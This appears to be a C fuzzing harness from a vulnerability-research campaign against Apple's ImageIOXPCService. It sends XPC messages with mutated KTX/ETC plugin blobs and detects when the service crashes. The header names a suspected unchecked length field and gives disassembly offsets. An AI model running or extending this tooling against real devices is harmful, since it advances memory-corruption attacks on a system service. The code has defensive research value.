// APPLEWORM structure-preserving XPC parser campaign harness for
// ImageIO:ETCReadPlugin::decodeETCtoRGBX -> nv::DecompressETC_EAC
//
// Reads a 32-byte mutation record from the file passed as argv[1], keeps a
// valid KTX template fixed, and delivers the mutated XPC plugin blob to
// com.apple.ImageIOXPCService. If the distinct victim crashes, the harness
// raises SIGSEGV so AFL records a crash.
//
// Disasm anchor (live dyld shared cache, 27.0/26A434):
//   ETCReadPlugin::decodeETCtoRGBX@0x18e0d298c trusts lengths[idx] from the
//   XPC plugin imp blob at offset 0x120. The only bound checked is
//   len >= blocksX*blocksY*bytesPerBlock (cmp x4, x11; b.lt err). The BC
//   sibling got a min(len, fileSize-offsets[idx]) clamp in 25G72; ETC did not.
//
// Trusted field: lengths[0] in the imp blob, byte offset 0x120.
// Mutation scope: width, height, rowBytes, glInternalFormat, image_type,
//                 offset[0], lengths[0]. All other XPC/state bytes are copied
//                 from the server-captured template unchanged.

#include <dispatch/dispatch.h>
#include <dlfcn.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <xpc/xpc.h>

#include <CoreFoundation/CoreFoundation.h>
#include <IOSurface/IOSurface.h>

extern pid_t xpc_connection_get_pid(xpc_connection_t);
static const char *kSvc = "com.apple.ImageIOXPCService";

/* Input mutation record. AFL mutates this while the harness keeps the rest
 * of the XPC blob valid. All multi-byte fields are little-endian. */
typedef struct __attribute__((packed)) {
    uint32_t width;       /* base blob +0x6c  */
    uint32_t height;      /* base blob +0x70  */
    uint32_t fmt;         /* etc blob  +0x0c (glInternalFormat) */
    uint32_t itype;       /* src image type: 1 (IOSurface) or 3 (buffer) */
    uint32_t rowBytes;    /* base blob +0x74; 0 => width*4 */
    uint32_t reserved;
    uint64_t off0;        /* imp blob  +0x20  */
    uint64_t len0;        /* imp blob  +0x120 (trusted length) */
} etc_seed_t;

static unsigned char *g_file;
static size_t g_len;
static xpc_object_t g_state = NULL;
static pid_t g_peer = 0;

static IOSurfaceRef g_surf = NULL;
static uint32_t g_sW = 64, g_sH = 64, g_sBPR = 256;

static void num(CFMutableDictionaryRef d, CFStringRef k, uint32_t v) {
    CFNumberRef n = CFNumberCreate(NULL, kCFNumberSInt32Type, &v);
    CFDictionarySetValue(d, k, n);
    CFRelease(n);
}

static int make_surface(uint32_t w, uint32_t h, uint32_t bpr) {
    CFMutableDictionaryRef p = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    num(p, kIOSurfaceWidth, w);
    num(p, kIOSurfaceHeight, h);
    num(p, kIOSurfaceBytesPerElement, 4);
    num(p, kIOSurfaceBytesPerRow, bpr);
    num(p, kIOSurfacePixelFormat, 0x42475241 /* BGRA */);
    g_surf = IOSurfaceCreate(p);
    CFRelease(p);
    if (!g_surf) return 0;
    return 1;
}

static void fill_src(xpc_object_t m, const unsigned char *data, size_t len,
                     uint64_t itype) {
    xpc_object_t src = xpc_dictionary_create(NULL, NULL, 0);
    size_t hdr = len < 4096 ? len : 4096;
    xpc_dictionary_set_data(src, "iio_xpc_src_header_data", data, hdr);
    xpc_dictionary_set_data(src, "iio_xpc_src_data", data, len);
    xpc_dictionary_set_string(src, "iio_xpc_src_hint_string", "org.khronos.ktx");
    xpc_dictionary_set_uint64(src, "iio_xpc_src_file_size", len);
    uint64_t opts[3] = {(uint64_t)-1, (uint64_t)-1, 0};
    xpc_dictionary_set_data(src, "iio_xpc_src_header_options", opts, sizeof opts);
    xpc_dictionary_set_string(src, "iio_xpc_src_utitype", "org.khronos.ktx");
    xpc_dictionary_set_uint64(src, "iio_xpc_src_ostype", 0x4B455443 /* KETC */);
    xpc_dictionary_set_uint64(src, "iio_xpc_src_image_index", 0);
    xpc_dictionary_set_uint64(src, "iio_xpc_src_image_type", itype);
    xpc_dictionary_set_value(m, "iio_xpc_src", src);
}

static xpc_object_t mut_data(const void *b, size_t n,
                             const etc_seed_t *s,
                             int is_base, int is_etc, int is_imp) {
    unsigned char *c = malloc(n);
    memcpy(c, b, n);
    if (is_base && n == 0x108) {
        *(uint32_t *)(c + 0x6c) = s->width;
        *(uint32_t *)(c + 0x70) = s->height;
        *(uint32_t *)(c + 0x74) = s->rowBytes ? s->rowBytes : s->width * 4;
        *(uint32_t *)(c + 0x14) = 0x4B455443; /* ostype KETC */
        *(uint32_t *)(c + 0x18) = 0;          /* levelIdx */
    } else if (is_etc && n == 0x30) {
        *(uint32_t *)(c + 0x08) = 1;          /* levelCount */
        *(uint32_t *)(c + 0x0c) = s->fmt;     /* glInternalFormat */
        *(uint32_t *)(c + 0x10) = s->width;
        *(uint32_t *)(c + 0x14) = s->height;
    } else if (is_imp && n == 0x220) {
        *(uint64_t *)(c + 0x20) = s->off0;
        *(uint64_t *)(c + 0x120) = s->len0;
    }
    xpc_object_t d = xpc_data_create(c, n);
    free(c);
    return d;
}

static xpc_object_t send_msg(int usestate, int mutate, const etc_seed_t *s,
                             int wantcb) {
    dispatch_queue_t q = dispatch_queue_create("iioetc", NULL);
    xpc_connection_t c = xpc_connection_create(kSvc, q);
    xpc_connection_set_event_handler(c, ^(xpc_object_t e) { (void)e; });
    xpc_connection_resume(c);

    xpc_object_t m = xpc_dictionary_create(NULL, NULL, 0);
    xpc_dictionary_set_uint64(m, "iio_xpc_message_id", 6);
    xpc_dictionary_set_uint64(m, "iio_xpc_transacion_id", usestate ? 60 : 1);
    xpc_dictionary_set_uint64(m, "iio_xpc_msg_pid", getpid());
    xpc_dictionary_set_value(m, "iio_xpc_msg", xpc_dictionary_create(NULL, NULL, 0));
    fill_src(m, g_file, g_len, s->itype);

    xpc_object_t cb = xpc_dictionary_create(NULL, NULL, 0);
    if (wantcb && !getenv("APPLEWORM_NOCB_DESTHINTS")) {
        size_t dst = (size_t)s->width * (size_t)s->height * 4;
        xpc_dictionary_set_uint64(cb, "iio_xpc_cb_decode_image_buffer_size", dst);
        xpc_dictionary_set_uint64(cb, "iio_xpc_cb_block_rowbytes", (uint64_t)s->width * 4);
        double r[4] = {0, 0, (double)s->width, (double)s->height};
        xpc_dictionary_set_data(cb, "iio_xpc_cb_block_cgrect", r, sizeof r);
        if (g_surf) {
            xpc_object_t xs = IOSurfaceCreateXPCObject(g_surf);
            if (xs) {
                xpc_dictionary_set_value(cb, "iio_xpc_cb_decode_iosurface", xs);
                xpc_release(xs);
            }
        }
    }
    xpc_dictionary_set_value(m, "iio_xpc_cb", cb);
    xpc_dictionary_set_value(m, "iio_xpc_permission", xpc_dictionary_create(NULL, NULL, 0));

    xpc_object_t plug = xpc_dictionary_create(NULL, NULL, 0);
    if (usestate && g_state) {
        xpc_dictionary_apply(g_state, ^bool(const char *k, xpc_object_t v) {
            const void *p = (xpc_get_type(v) == XPC_TYPE_DATA) ? xpc_data_get_bytes_ptr(v) : NULL;
            size_t l = p ? xpc_data_get_length(v) : 0;
            xpc_object_t nv = NULL;
            if (mutate && p && strstr(k, "_etc_imp")) {
                nv = mut_data(p, l, s, 0, 0, 1);
            } else if (mutate && p && strstr(k, "plugin_data_etc")) {
                nv = mut_data(p, l, s, 0, 1, 0);
            } else if (mutate && p && strcmp(k, "iio_xpc_plugin_data") == 0) {
                nv = mut_data(p, l, s, 1, 0, 0);
            }
            xpc_dictionary_set_value(plug, k, nv ? nv : v);
            return true;
        });
    }
    xpc_dictionary_set_string(plug, "iio_xpc_plugin_client_identity", "appleworm");
    xpc_dictionary_set_value(m, "iio_xpc_plugin", plug);

    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block xpc_object_t out = NULL;
    __block int died = 0;
    xpc_connection_send_message_with_reply(c, m, q, ^(xpc_object_t r) {
        char *d = xpc_copy_description(r);
        if (getenv("APPLEWORM_DEBUG_REPLY")) fprintf(stderr, "REPLY_DESC: %s\n", d);
        if (strstr(d, "XPCErrorDescription")) died = 1;
        else out = xpc_retain(r);
        free(d);
        dispatch_semaphore_signal(sem);
    });
    fprintf(stderr, "WAITING_FOR_REPLY\n");
    long _wrc = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 25ll * NSEC_PER_SEC));
    fprintf(stderr, "WAIT_DONE rc=%ld out=%p\n", _wrc, (void*)out);

    pid_t pp = xpc_connection_get_pid(c);
    if (pp > 0) g_peer = pp;
    xpc_connection_cancel(c);
    dispatch_release(q);
    (void)died;
    return out;
}

static int read_seed(const char *path, etc_seed_t *s) {
    FILE *f = fopen(path, "rb");
    if (!f) return 0;
    size_t n = fread(s, 1, sizeof(*s), f);
    fclose(f);
    return n == sizeof(*s);
}

static int read_ktx(const char *path) {
    FILE *f = fopen(path, "rb");
    if (!f) return 0;
    fseek(f, 0, SEEK_END);
    g_len = ftell(f);
    fseek(f, 0, SEEK_SET);
    g_file = malloc(g_len);
    if (fread(g_file, 1, g_len, f) != g_len) { free(g_file); g_file = NULL; return 0; }
    fclose(f);
    return 1;
}

int main(int argc, char **argv) {
    fprintf(stderr, "MAIN_START\n");
    setvbuf(stderr, NULL, _IONBF, 0);
    if (argc < 2) {
        fprintf(stderr, "usage: %s <mutation-file>\n", argv[0]);
        return 2;
    }

    etc_seed_t seed;
    if (!read_seed(argv[1], &seed)) {
        fprintf(stderr, "READ_SEED_FAILED\n");
        return 2;
    }

    const char *root = getenv("APPLEWORM_ROOT");
    char ktx_path[1024];
    if (root) {
        snprintf(ktx_path, sizeof(ktx_path),
                 "%s/work/coverage-fuzz/imageio-etc-xpc/seeds/template.ktx", root);
    } else {
        ktx_path[0] = '\0';
    }
    const char *env_ktx = getenv("APPLEWORM_ETC_KTX_TEMPLATE");
    if (env_ktx) snprintf(ktx_path, sizeof(ktx_path), "%s", env_ktx);
    if (!ktx_path[0]) {
        fprintf(stderr, "set APPLEWORM_ROOT or APPLEWORM_ETC_KTX_TEMPLATE\n");
        return 2;
    }

    if (!read_ktx(ktx_path)) {
        fprintf(stderr, "READ_KTX_FAILED %s\n", ktx_path);
        return 2;
    }

    if (!dlopen("/System/Library/Frameworks/ImageIO.framework/ImageIO", RTLD_NOW)) {
        fprintf(stderr, "DLOPEN_FAILED\n");
        return 3;
    }

    /* Always materialize the real IOSurface backing, independent of itype,
     * to test decodeImageImp's wrong-size-munmap branch (w20==3 dest-type
     * still receives a non-null __IOSurface** per
     * work/leads/imageio-etc-xpc-plugin-rowbytes-stride/notes/wrong-size-munmap-26B118.md) */
    if (!getenv("APPLEWORM_NO_SURFACE")) {
        uint32_t sw = g_sW, sh = g_sH, sbpr = g_sBPR;
        const char *ew = getenv("APPLEWORM_SURF_W"); if (ew) sw = (uint32_t)strtoul(ew, NULL, 0);
        const char *eh = getenv("APPLEWORM_SURF_H"); if (eh) sh = (uint32_t)strtoul(eh, NULL, 0);
        const char *eb = getenv("APPLEWORM_SURF_BPR"); if (eb) sbpr = (uint32_t)strtoul(eb, NULL, 0);
        if (!make_surface(sw, sh, sbpr)) {
            fprintf(stderr, "SURFACE_CREATE_FAILED\n");
            return 3;
        }
    }

    fprintf(stderr, "PHASE_A_CAPTURE\n");
    /* Phase A: capture server-side plugin state for this KTX file.
       Use itype=0 for capture so the service does not require a callback/iosurface. */
    etc_seed_t capture_seed = seed;
    capture_seed.itype = 0;
    xpc_object_t cap = send_msg(0, 0, &capture_seed, 0);
    if (cap) {
        xpc_object_t p = xpc_dictionary_get_dictionary(cap, "iio_xpc_plugin");
        if (p) g_state = xpc_retain(p);
    }
    if (cap) xpc_release(cap);
    if (!g_state) {
        fprintf(stderr, "STATE_CAPTURE_FAILED\n");
        return 4;
    }

    /* Phase B: send the mutated blob and ask for decode. */
    pid_t victim = g_peer;
    xpc_object_t rsp = send_msg(1, 1, &seed, 1);
    if (rsp) xpc_release(rsp);

    /* Give the XPC service time to fault before we check. */
    sleep(2);
    int alive = (victim > 0 && kill(victim, 0) == 0) ? 1 : 0;

    fprintf(stderr, "VICTIM_PID=%d ALIVE=%d W=%u H=%u fmt=0x%x itype=%u len0=0x%llx off0=0x%llx\n",
            (int)victim, alive, seed.width, seed.height, seed.fmt, seed.itype,
            (unsigned long long)seed.len0, (unsigned long long)seed.off0);

    if (!alive) {
        /* Distinct victim crashed. Raise SIGSEGV in the harness so AFL
         * records a crash while the real evidence is the ImageIOXPCService IPS. */
        raise(SIGSEGV);
    }
    return 0;
}
